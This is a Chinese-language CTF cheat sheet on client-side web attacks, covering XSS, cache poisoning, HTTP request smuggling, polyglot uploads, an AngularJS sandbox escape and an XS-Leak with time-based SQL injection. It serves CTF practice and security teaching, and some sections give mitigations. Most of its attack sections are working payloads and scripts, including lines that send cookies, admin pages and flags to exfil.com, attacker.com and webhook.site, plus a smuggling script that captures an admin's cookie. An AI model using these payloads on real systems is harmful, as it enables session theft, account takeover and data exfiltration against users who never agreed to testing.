# CTF Web - 客户端攻击

## 目录
- [XSS Payload](#xss-payloads)
  - [基础](#basic)
  - [Cookie 渗出](#cookie-exfiltration)
  - [过滤器绕过](#filter-bypass)
  - [十六进制/Unicode 绕过](#hexunicode-bypass)
- [通过受信任后端路由绕过 DOMPurify](#dompurify-bypass-via-trusted-backend-routes)
- [JavaScript 字符串替换利用](#javascript-string-replace-exploitation)
- [客户端路径遍历（CSPT）](#client-side-path-traversal-cspt)
- [缓存投毒](#cache-poisoning)
  - [X-Forwarded-Host CDN 模板抓取投毒（CSAW 2018）](#x-forwarded-host-cdn-template-fetch-poisoning-csaw-2018)
- [隐藏的 DOM 元素](#hidden-dom-elements)
- [React 受控输入的编程式填充](#react-controlled-input-programmatic-filling)
- [Magic Link + 重定向链 XSS](#magic-link--redirect-chain-xss)
- [通过文件扩展名确定 Content-Type](#content-type-via-file-extension)
- [通过 jQuery Hashchange 的 DOM XSS（Crypto-Cat）](#dom-xss-via-jquery-hashchange-crypto-cat)
- [Shadow DOM XSS](#shadow-dom-xss)
- [DOM Clobbering + MIME 不匹配](#dom-clobbering--mime-mismatch)
- [通过缓存代理的 HTTP 请求走私](#http-request-smuggling-via-cache-proxy)
- [CSS/JS 付费墙绕过](#cssjs-paywall-bypass)
- [JPEG+HTML Polyglot XSS（EHAX 2026）](#jpeghtml-polyglot-xss-ehax-2026)
- [JSFuck 解码](#jsfuck-decoding)
- [通过覆盖 charAt/trim 的 AngularJS 1.x 沙箱逃逸（Google CTF 2017）](#angularjs-1x-sandbox-escape-via-charattrim-override-google-ctf-2017)
- [管理员 Bot 的 javascript: URL Scheme 绕过（DiceCTF 2026）](#admin-bot-javascript-url-scheme-bypass-dicectf-2026)
- [通过图片加载计时 + GraphQL CSRF 的 XS-Leak（HTB GrandMonty）](#xs-leak-via-image-load-timing--graphql-csrf-htb-grandmonty)
  - [工作原理](#why-it-works)
  - [第 1 步 —— 通过 meta refresh 重定向 bot（CSP 绕过）](#step-1--redirect-bot-via-meta-refresh-csp-bypass)
  - [第 2 步 —— 通过图片加载的时间预言机](#step-2--timing-oracle-via-image-loads)
  - [第 3 步 —— 逐字符提取](#step-3--character-by-character-extraction)
  - [第 4 步 —— 托管利用代码并建立隧道](#step-4--host-exploit-and-tunnel)
- [jQuery `$(location.hash)` CSS 选择器计时泄漏（hxp 2018）](#jquery-locationhash-css-selector-timing-leak-hxp-2018)

---

## 现代浏览器与客户端补充（2025/2026）

### 浏览器 `postMessage` origin 混淆

应用可能信任来自任意窗口的消息，因为它只检查 `event.data` 而忽略 `event.origin` / `event.source`。这是经典的跨窗口信任边界漏洞，常见于 OAuth 弹窗、管理仪表盘和 callback 流程。

**Payload 模式：**
```javascript
window.addEventListener('message', (e) => {
  if (e.data && e.data.token) {
    localStorage.setItem('token', e.data.token);
  }
});
```

**缓解：** 校验 `event.origin === expectedOrigin`，检查 `event.source`，并将该值与一次性 nonce 或 state 参数结合。

### `window.open()` 与 opener 泄漏

应用打开的弹窗仍可能通过 `window.opener` 被访问，尤其是当应用使用同源 callback 或管理流程时。如果子页面能够调用 `window.opener.postMessage(...)` 或访问全局状态，那么伪造的登录 token 或 callback 就能被注入父窗口。

**快速测试：** 检查是否使用了 `noopener` / `noreferrer`，以及不应保留父窗口访问权限的页面是否将 `opener` 设为 `null`。

### Blob / File / data URL 渗出

Data URL 和 blob URL 并非总是无害的；在某些情况下，它们提供了通过 `fetch`、`iframe` 或 `URL.createObjectURL` 流程渗出隐藏数据的方式。当 MIME 类型不正确时，浏览器还可能把 `data:` 或 `blob:` 响应当作可脚本化内容处理。

**检查清单：**
- 检查 iframe 和 worker 中的 `blob:` 与 `data:` URL
- 确认 MIME 类型是否根据用户可控的文件名或内容推断
- 确保在不受信任的 frame 上强制执行 `sandbox` 和 `allow-scripts`

### 客户端信任边界漂移

现代 CTF 前端常常偏离后端的假设：
- UI 在发送前检查某个字段
- 后端接受不同的字段或后续请求
- 浏览器状态在服务器状态更新之前或之后被修改

**最佳实践：** 比较 DOM、API payload 和服务器端校验实际接受的内容；许多“仅前端”漏洞实际上都是 API 信任边界问题。

---

## XSS Payload

### 基础
```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<input onfocus=alert(1) autofocus>
```

### Cookie 渗出
```html
<script>fetch('https://exfil.com/?c='+document.cookie)</script>
<img src=x onerror="fetch('https://exfil.com/?c='+document.cookie)">
```

### 过滤器绕过
```html
<ScRiPt>alert(1)</ScRiPt>           <!-- Case mixing -->
<script>alert`1`</script>           <!-- Template literal -->
<img src=x onerror=alert&#40;1&#41;>  <!-- HTML entities -->
<svg/onload=alert(1)>               <!-- No space -->
```

### 十六进制/Unicode 绕过
- 十六进制编码：`\x3cscript\x3e`
- HTML 实体：`&#60;script&#62;`

---

## 通过受信任后端路由绕过 DOMPurify

前端在自动保存前做 sanitize，但后端信任自动保存 —— 不做 sanitize。
利用方式：直接向 `/api/autosave` POST XSS payload。

---

## JavaScript 字符串替换利用

`.replace()` special patterns: `$\`` = content BEFORE match, `$'` = content AFTER match
Payload: `<img src="abc$\`<img src=x onerror=alert(1)>">`

---

## 客户端路径遍历（CSPT）

前端 JS 在 fetch 中使用 URL 参数而不做校验：
```javascript
const profileId = urlParams.get("id");
fetch("/log/" + profileId, { method: "POST", body: JSON.stringify({...}) });
```
利用：`/user/profile?id=../admin/addAdmin` → 携带 CSRF body 抓取 `/admin/addAdmin`

参数污染：`/user/profile?id=1&id=../admin/addAdmin`（后端使用第一个，前端使用最后一个）

---

## 缓存投毒

CDN/缓存仅以 URL 作为 key：
```python
requests.get(f"{TARGET}/search?query=harmless", data=f"query=<script>evil()</script>")
# All visitors to /search?query=harmless get XSS
```

### X-Forwarded-Host CDN 模板抓取投毒（CSAW 2018）

**模式：** 位于应用前方的 CDN 仅以路径 + 查询串作为缓存响应 key。后端 Mustache 模板会渲染一个 `<script src="https://{{host}}/cdn/app.js">` 标签，其中 `{{host}}` 来自 `X-Forwarded-Host` 头。攻击者发送一个带有 `X-Forwarded-Host: attacker.tld` 的请求，Varnish 会缓存该响应 120 秒，随后每位访问者都会从攻击者源加载 JavaScript。

```http
GET /cdn/app.js HTTP/1.1
Host: target.tld
X-Forwarded-Host: attacker.tld
```

```python
import requests, time
# Poison the cache
requests.get("https://target.tld/cdn/app.js",
             headers={"X-Forwarded-Host": "attacker.tld"})
# Within the 120s TTL any visitor pulls https://attacker.tld/cdn/app.js
```

**关键洞察：** 缓存 key 很少包含请求头，即使这些头会进入响应体。只要响应被缓存，任何被后端反射进 HTML 的头（`Host`、`X-Forwarded-Host`、`X-Original-URL`、`X-Rewrite-URL`、`Forwarded`）都会成为 Web 缓存投毒载体。使用 `Vary: X-Forwarded-Host` 或在边缘剥离这些头；攻击者会使用 Burp Param Miner（`unkeyed header discovery`）来寻找它们。

**参考：** CSAW CTF Qualification Round 2018 — Hacker Movie Club, writeup 11277

---

## 隐藏的 DOM 元素

Proof/flag 位于 `display: none`、`visibility: hidden`、`opacity: 0` 或屏幕外元素中：
```javascript
document.querySelectorAll('[style*="display: none"], [hidden]')
  .forEach(el => console.log(el.id, el.textContent));

// Find all hidden content
document.querySelectorAll('*').forEach(el => {
  const s = getComputedStyle(el);
  if (s.display === 'none' || s.visibility === 'hidden' || s.opacity === '0')
    if (el.textContent.trim()) console.log(el.tagName, el.id, el.textContent.trim());
});
```

---

## React 受控输入的编程式填充

React 会忽略直接对 `.value` 的赋值。使用原生 setter + 事件：
```javascript
const input = document.querySelector('input[placeholder="SDG{...}"]');
const nativeSetter = Object.getOwnPropertyDescriptor(
  window.HTMLInputElement.prototype, 'value'
).set;
nativeSetter.call(input, 'desired_value');
input.dispatchEvent(new Event('input', { bubbles: true }));
input.dispatchEvent(new Event('change', { bubbles: true }));
```

适用于 React、Vue、Angular。对于通过 DevTools 进行自动化表单填充至关重要。

---

## Magic Link + 重定向链 XSS
```javascript
// /magic/:token?redirect=/edit/<xss_post_id>
// Sets auth cookies, then redirects to attacker-controlled XSS page
```

---

## 通过文件扩展名确定 Content-Type
```javascript
// @fastify/static determines Content-Type from extension
noteId = '<img src=x onerror="alert(1)">.html'
// Response: Content-Type: text/html → XSS
```

---

## 通过 jQuery Hashchange 的 DOM XSS（Crypto-Cat）

**模式：** jQuery 的 `$()` 选择器 sink 结合 `location.hash` 来源和 `hashchange` 事件处理器。现代 jQuery 补丁阻止了直接的 `$(location.hash)` HTML 注入，但由 iframe 触发的 hashchange 可以绕过它。

**存在漏洞的模式：**
```javascript
$(window).on('hashchange', function() {
    var element = $(location.hash);
    element[0].scrollIntoView();
});
```

**通过 iframe 利用：** 将目标加载进 iframe，然后通过 `onload` 修改 hash，从而在没有用户直接交互的情况下触发 hashchange：
```html
<iframe src="https://vulnerable.com/#"
  onload="this.src+='<img src=x onerror=print()>'">
</iframe>
```

**关键洞察：** iframe 的 `onload` 在初次加载后触发，随后修改 `this.src` 会在目标页面中触发 `hashchange` 事件。hash 内容（`<img src=x onerror=print()>`）经过 jQuery 的 `$()`，后者将其解释为 HTML，从而创建一个带有 XSS payload 的 DOM 元素。

**检测：** 寻找 `$(location.hash)`、`$(window.location.hash)`，或任何接受来自 URL fragment 的用户可控输入的 jQuery 选择器。

---

## Shadow DOM XSS

**Closed Shadow DOM 渗出（Pragyan 2026）：** 用 Proxy 包裹 `attachShadow` 以捕获 shadow root 引用：
```javascript
var _r, _o = Element.prototype.attachShadow;
Element.prototype.attachShadow = new Proxy(_o, {
  apply: (t, a, b) => { _r = Reflect.apply(t, a, b); return _r; }
});
// After target script creates shadow DOM, _r contains the root
```

**间接 eval 作用域逃逸：** `(0,eval)('code')` 可逃逸 `with(document)` 作用域限制。

**通过 avatar URL 夹带 payload：** 将完整 JS payload 编码进 avatar URL 固定前缀之后，用 `avatar.slice(N)` 提取：
```html
<svg/onload=(0,eval)('eval(avatar.slice(24))')>
```

**`</script>` 注入（Shadow Fight 2）：** 关键词过滤器经常遗漏 HTML 结构标签。`</script>` 关闭现有 script 上下文，`<script src=//evil>` 加载外部脚本。外部脚本从 `document.scripts[].textContent` 读取 flag。

---

## DOM Clobbering + MIME 不匹配

**MIME 类型混淆（Pragyan 2026）：** CDN/服务器检查 `.jpeg` 但不检查 `.jpg` → 把 `.jpg` 作为 `text/html` 提供 → JPEG polyglot 中的 HTML 作为页面执行。

**基于表单的 DOM clobbering：**
```html
<form id="config"><input name="canAdminVerify" value="1"></form>
<!-- Makes window.config.canAdminVerify truthy, bypassing JS checks -->
```

---

## 通过缓存代理的 HTTP 请求走私

**缓存代理失步（Pragyan 2026）：** 当缓存 TCP 代理返回缓存响应却不消费请求体时，剩余的字节会被解析为下一个请求。

**Cookie 窃取模式：**
1. 创建一个可缓存资源（例如博客文章）
2. 发送请求：缓存 URL + 追加一个不完整的 POST（较大的 Content-Length，部分 body）
3. 缓存代理返回缓存响应，不消费 POST body
4. 管理员 bot 的下一个请求字节会填入该 POST body → 被存储到服务器上
5. 读取已存储的请求以提取管理员的 cookie

```python
inner_req = (
    f"POST /create HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    f"Cookie: session={user_session}\r\n"
    f"Content-Length: 256\r\n"  # Large, but only partial body sent
    f"\r\n"
    f"content=LEAK_"  # Victim's request completes this
)
outer_req = (
    f"GET /cached-page HTTP/1.1\r\n"
    f"Content-Length: {len(inner_req)}\r\n"
    f"\r\n"
).encode() + inner_req
```

---

## CSS/JS 付费墙绕过

**模式（Great Paywall, MetaCTF 2026）：** 文章内容完整存在于 HTML 中，但被 CSS/JS 覆盖层（`position: fixed; z-index: 99999; backdrop-filter: blur(...)` 以及一个“Subscribe”CTA）隐藏在下方。

**快速解法：** 用 `curl` 请求该页面 —— 没有 CSS/JS 渲染，意味着完整文章（以及 flag）就在原始 HTML 中。

```bash
curl -s https://target/article | grep -i "flag\|CTF{"
```

**替代方法：**
- 在浏览器中查看页面源代码（Ctrl+U）
- 浏览器 DevTools → 删除覆盖层元素
- 在浏览器设置中禁用 JavaScript
- 在控制台中执行 `document.querySelector('#paywall-overlay').remove()`
- Googlebot user-agent：`curl -H "User-Agent: Googlebot" https://target/article`

**关键洞察：** 许多付费墙是客户端 DOM 覆盖层 —— 内容始终存在于 HTML 中。Leetspeak 提示 “paywalls are just DOM” 证实了这一点。在尝试更复杂的方法之前，始终先试 `curl` 或 view-source。

**检测：** 在页面源代码中寻找 `<div>` 元素，带有 `position: fixed`、高 `z-index` 和 `backdrop-filter: blur()` —— 这些就是基于覆盖层的付费墙。

---

## JPEG+HTML Polyglot XSS（EHAX 2026）

**模式（Metadata Meyham）：** 文件上传接受 JPEG，并以宽松的 MIME 类型提供上传的文件。管理员 bot 会访问被举报的文件。

**攻击：** 构造一个 JPEG+HTML polyglot —— 合法的 JPEG 头后跟 HTML/JS payload：
```python
from PIL import Image
import io

# Create minimal valid JPEG
img = Image.new('RGB', (1,1), color='red')
buf = io.BytesIO()
img.save(buf, 'JPEG', quality=1)
jpeg_data = buf.getvalue()

# HTML payload appended after JPEG data
html_payload = '''<!DOCTYPE html>
<html><body><script>
(async function(){
  // Fetch admin page content
  var r = await fetch("/admin");
  var t = await r.text();
  // Exfiltrate via self-upload (stays on same origin)
  var j = new Uint8Array([255,216,255,224,0,16,74,70,73,70,0,1,1,0,0,1,0,1,0,0,255,217]);
  var b = new Blob([j], {type:'image/jpeg'});
  var f = new FormData();
  f.append('file', b, 'FLAG_' + btoa(t).substring(0,100) + '.jpg');
  await fetch('/upload', {method:'POST', body:f});
  // Also try external webhook
  new Image().src = "https://webhook.site/YOUR_ID?d=" + encodeURIComponent(t.substring(0,500));
})();
</script></body></html>'''

polyglot = jpeg_data + b'\n' + html_payload.encode()
# Upload as .html with image/jpeg content type
```

**PoW 绕过：** 许多 CTF 举报端点要求 SHA-256 proof-of-work：
```python
import hashlib
nonce = 0
while True:
    h = hashlib.sha256((challenge + str(nonce)).encode()).hexdigest()
    if h.startswith('0' * difficulty):
        break
    nonce += 1
```

**渗出方法（按可靠性排序）：**
1. **自上传：** 抓取 `/admin`，把结果作为文件名上传 → 检查 `/files` 中是否有新上传
2. **Webhook：** `fetch('https://webhook.site/ID?flag='+data)` —— 可能被 CSP 阻止
3. **DNS 渗出：** `new Image().src = 'http://'+btoa(flag)+'.attacker.com'` —— 绕过大多数 CSP

**关键洞察：** JPEG 文件能容忍尾部附加数据。当 MIME 允许时，浏览器会解析响应中任意位置的 HTML。这个 polyglot 同时是合法的 JPEG 和合法的 HTML。

---

## JSFuck 解码

**模式（JShit, PascalCTF 2026）：** 页面源代码包含 JSFuck（仅使用 `[]()!+`）。通过去掉结尾的 `()()` 并在 Node.js 中调用 `.toString()` 来解码：
```javascript
const code = fs.readFileSync('jsfuck.js', 'utf8');
// Remove last () to get function object instead of executing
const func = eval(code.slice(0, -2));
console.log(func.toString());  // Reveals original code with hardcoded flag
```

---

## 通过覆盖 charAt/trim 的 AngularJS 1.x 沙箱逃逸（Google CTF 2017）

**模式：** 1.6 之前的 AngularJS 版本会对 `{{ }}` 绑定中的表达式做沙箱隔离，以防任意 JavaScript 执行。该沙箱依赖 `charAt` 逐字符校验标识符。将 `charAt` 覆盖为 `trim`（在 `String.prototype` 上）以绕过检查，然后使用 `$eval` 执行任意 JS。

**Payload：**
```javascript
{{a=toString().constructor.prototype;a.charAt=a.trim;$eval('a,window.location="http://attacker.com/"+document.cookie,a')}}
```

**工作原理：**
1. `toString().constructor.prototype` 访问 `String.prototype`
2. `a.charAt=a.trim` 在所有字符串上把 `charAt` 替换为 `trim`
3. 沙箱对标识符调用 `charAt(0)` 进行校验 —— 但 `trim` 返回整个字符串而非单个字符
4. 这破坏了逐字符校验，允许任意表达式
5. `$eval('expression')` 在 Angular 作用域中求值任意 JavaScript

**针对不同 AngularJS 版本的较短变体：**
```javascript
<!-- AngularJS 1.5.x -->
{{x={'y':''.constructor.prototype};x['y'].charAt=[].join;$eval('x=alert(1)')}}

<!-- AngularJS 1.4.x -->
{{'a'.constructor.prototype.charAt=[].join;$eval('x=1} } };alert(1)//')}}

<!-- AngularJS 1.3.x -->
{{constructor.constructor('return window.location="http://attacker.com/"+document.cookie')()}}
```

**检测：** 在 HTML 中寻找 `ng-app` 或 `ng-controller` 指令、AngularJS 脚本引用（`angular.js` 或 `angular.min.js`），以及反射用户输入的 `{{ }}` 表达式绑定。

**关键洞察：** 沙箱依赖 `charAt` 校验标识符。把它替换为 `trim`（返回整个字符串）会绕过逐字符检查，从而允许任意表达式求值。AngularJS 1.6+ 完全移除了沙箱（承认它从来不是安全边界），但许多 CTF 和遗留应用仍在使用旧版本。

---

## 管理员 Bot 的 javascript: URL Scheme 绕过（DiceCTF 2026）

**模式（Mirror Temple）：** 管理员 bot 会导航到用户提供的 URL，并使用 `new URL()` 校验 —— 它只检查语法，不检查协议 scheme。`javascript:` URL 能通过校验，并在 bot 的已认证上下文中执行任意 JS。

**存在漏洞的校验：**
```javascript
try {
  new URL(targetUrl)   // Accepts javascript:, data:, file:, etc.
} catch {
  process.exit(1)
}
await page.goto(targetUrl, { waitUntil: "domcontentloaded" })
```

**利用：**
```bash
# 1. Create authenticated session (bot requires valid cookie)
curl -i -X POST 'https://target/postcard-from-nyc' \
  --data-urlencode 'name=test' \
  --data-urlencode 'flag=dice{test}' \
  --data-urlencode 'portrait='
# Extract save=... cookie from Set-Cookie header

# 2. Submit javascript: URL to report endpoint
curl -X POST 'https://target/report' \
  -H 'Cookie: save=YOUR_COOKIE' \
  --data-urlencode "url=javascript:fetch('/flag').then(r=>r.text()).then(f=>location='https://webhook.site/ID/?flag='+encodeURIComponent(f))"
```

**为什么 CSP/SRI 无济于事（B-Side 变体）：** B-Side 增加了内联 CSS、脚本上的 SRI 完整性哈希以及严格 CSP。这些都不起作用，因为 `javascript:` URL 是在**导航上下文**中执行的 —— bot 直接导航到该 JS URL，而不是注入到已存在的页面中。目标页面的 CSP 无关紧要，因为 JS 在任何页面加载之前就已运行。

**修复：**
```javascript
const u = new URL(targetUrl)
if (!['http:', 'https:'].includes(u.protocol)) {
  process.exit(1)
}
```

**关键洞察：** `new URL()` 是**语法**校验器，而非**安全**校验器。它接受 `javascript:`、`data:`、`file:`、`blob:` 以及其他危险 scheme。任何仅使用 `new URL()` 做校验的管理员 bot 或 SSRF 处理器都存在漏洞。务必显式将协议加入允许列表。

---

## 通过图片加载计时 + GraphQL CSRF 的 XS-Leak（HTB GrandMonty）

**模式：** 管理员 bot 访问攻击者页面 → JavaScript 向 `localhost` GraphQL 端点发起跨源请求 → 通过图片加载计时测量基于时间的 SQLi → 逐字符渗出数据。

### 工作原理

1. **GraphQL GET CSRF：** 许多 GraphQL 实现接受 GET 请求（不只是 POST+JSON）。带图片的 GET 请求可绕过 CORS preflight —— 无需 `OPTIONS` 检查。
2. **Bot 运行在 localhost：** 管理员 bot 的浏览器可以访问 `localhost:1337/graphql`，该地址对外部访问受限。
3. **图片错误计时：** `new Image().src = url` 在服务器响应后触发 `onerror`。如果 SQL `SLEEP(1)` 被执行，响应就会变慢 → 时间差揭示某个字符是否匹配。

### 第 1 步 —— 通过 meta refresh 重定向 bot（CSP 绕过）

当 CSP 阻止内联脚本时，利用 `<meta>` 重定向进行 HTML 注入：
```bash
curl -b cookies.txt "http://TARGET/api/chat/send" \
  -X POST -H "Content-Type: application/json" \
  -d '{"message": "<meta http-equiv=\"refresh\" content=\"0;url=https://ATTACKER/exploit.html\" />"}'
```

bot 会导航到攻击者页面，JavaScript 在那里自由执行（不同源，无 CSP 限制）。

### 第 2 步 —— 通过图片加载的时间预言机

```javascript
const imageLoadTime = (src) => {
    return new Promise((resolve) => {
        let start = performance.now();
        const img = new Image();
        img.onload = () => resolve(0);
        img.onerror = () => resolve(performance.now() - start);
        img.src = src;
    });
};

const xsLeaks = async (query) => {
    let imgURL = 'http://127.0.0.1:1337/graphql?query=' +
        encodeURIComponent(query);
    let delay = await imageLoadTime(imgURL);
    return delay >= 1000;  // SLEEP(1) threshold
};
```

### 第 3 步 —— 逐字符提取

```javascript
let sqlTemp = `query {
    RansomChat(enc_id: "123' and __LEFT__ = __RIGHT__)-- -")
    {id, enc_id, message, created_at} }`;

let readQueryTemp = `(select sleep(1) from dual where
    BINARY(SUBSTRING((select password from db.users
    where username = 'target'),__POS__,1))`;

let flag = '';
for (let pos = 1; ; pos++) {
    for (let c of charset) {
        let readQuery = readQueryTemp.replace('__POS__', pos);
        let sql = sqlTemp.replace('__LEFT__', readQuery)
                         .replace('__RIGHT__', `'${c}'`);
        if (await xsLeaks(sql)) {
            flag += c;
            new Image().src = exfilURL + '?d=' + encodeURIComponent(flag);
            break;
        }
    }
}
```

### 第 4 步 —— 托管利用代码并建立隧道

```bash
# Cloudflare Tunnel (recommended — no interstitial pages unlike ngrok)
cloudflared tunnel --url http://localhost:8888
python3 -m http.server 8888
```

**关键洞察：** GraphQL GET 请求完全绕过 CORS preflight —— `new Image().src` 触发的是简单 GET，无需 `OPTIONS`。结合基于时间的 SQLi（`SLEEP()`），图片 `onerror` 的计时就成了布尔预言机。bot 对 localhost 的访问把仅限 localhost 的 SQLi 变成了可远程利用的漏洞。

**检测：** 具备 HTML 注入的聊天/消息功能 + 管理员 bot + 存在 SQL 注入的 GraphQL 端点 + 仅限 localhost 的访问限制。

---

## jQuery `$(location.hash)` CSS 选择器计时泄漏（hxp 2018）

**模式：** 目标页面调用 `$(location.hash).addClass(...)`。传入一个可被解析为 CSS 选择器的 URL fragment 会导致 jQuery 调用 Sizzle，后者遍历 DOM 并匹配该选择器。堆叠深度嵌套的 `:has()` 伪类会让选择器求值时间可预测地暴增（约 2 秒）—— 且只在该选择器*匹配*时发生 —— 从而对 bot DOM 暴露的任何属性（例如 `body[data-user-id^='1']`）创建布尔计时预言机。

```text
http://127.0.0.1/?id=...#*:has(*:has(*:has(*:has(*:has(body[data-user-id^='1'])))))
```

通过触发两个 `new Image().src` 请求到攻击者控制的端点（`/firstping`、`/secondping`），围绕 `addClass` 调用并测量时间差来渗出：约 20 ms = 不匹配，约 2 s = 匹配。

**关键洞察：** jQuery 的 `$` 在参数为字符串时，会把以 `<` 开头的内容当作 HTML，其余一切当作选择器。任何允许攻击者把任意文本放入 `$()` 的 sink，都会同时成为 XSS 与选择器计时预言机。

**参考：** hxp CTF 2018 — µblog, writeup 12554
